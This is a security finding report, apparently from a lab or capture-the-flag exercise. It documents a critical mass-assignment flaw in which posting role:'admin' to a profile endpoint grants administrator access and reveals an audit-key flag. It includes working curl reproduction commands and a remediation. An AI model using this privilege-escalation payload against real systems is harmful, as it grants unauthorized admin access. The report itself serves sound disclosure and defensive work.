---
id: FIND-005
title: Mass Assignment of role=admin via POST /api/v2/account/profile
severity: critical
cvss: 9.1
category: mass-assignment
endpoint: POST /api/v2/account/profile
verification_status: verified
verification_rationale: "Fresh positive reproduction f005_auditkey_pos.json returned WSB{mass-assignment-admin} after role:admin mass assignment; negative control f005_auditkey_before.json returned 'admin role required'. Mass assignment confirmed."
report_status: draft
---

# FIND-005 — Mass Assignment (`role:admin`) on `/api/v2/account/profile`

## Summary
The profile update endpoint accepts and persists the `role` field from the
request body. Sending `role:"admin"` escalates the account to administrator,
which unlocks `/api/v2/admin/audit-key`.

## Proof string
`POST /api/v2/account/profile` with `{"uid":1,"email":"alice@lab.local","tier":"gold","role":"admin"}`
→ `{"ok":true,"profile":{"email":"alice@lab.local","id":1,"role":"admin","tier":"gold","username":"alice"}}`

Then `GET /api/v2/admin/audit-key` → **`{"audit_key":"WSB{mass-assignment-admin}","ok":true,"uid":1}`**

## Reproduction
```
curl -s -X POST -H 'Content-Type: application/json' \
  -d '{"uid":1,"email":"alice@lab.local","tier":"gold","role":"admin"}' \
  http://host.docker.internal:5001/api/v2/account/profile
curl -s http://host.docker.internal:5001/api/v2/admin/audit-key
# → {"audit_key":"WSB{mass-assignment-admin}","ok":true,"uid":1}
```

## Evidence
- `findings/evidence/05_mass_assignment_profile.json`
- `findings/evidence/05_mass_assignment_auditkey.json`

## Impact
Privilege escalation from a normal user to administrator without authorization,
leading to access to admin-only data (audit key) and administrative functions.

## Remediation
Use an explicit allowlist of updatable fields (email, tier) and never bind
`role`/`is_admin` from request input. Enforce server-side authorization on
role changes.

## Uncertainty
Confirmed by direct observation. Lab state was reset after testing.
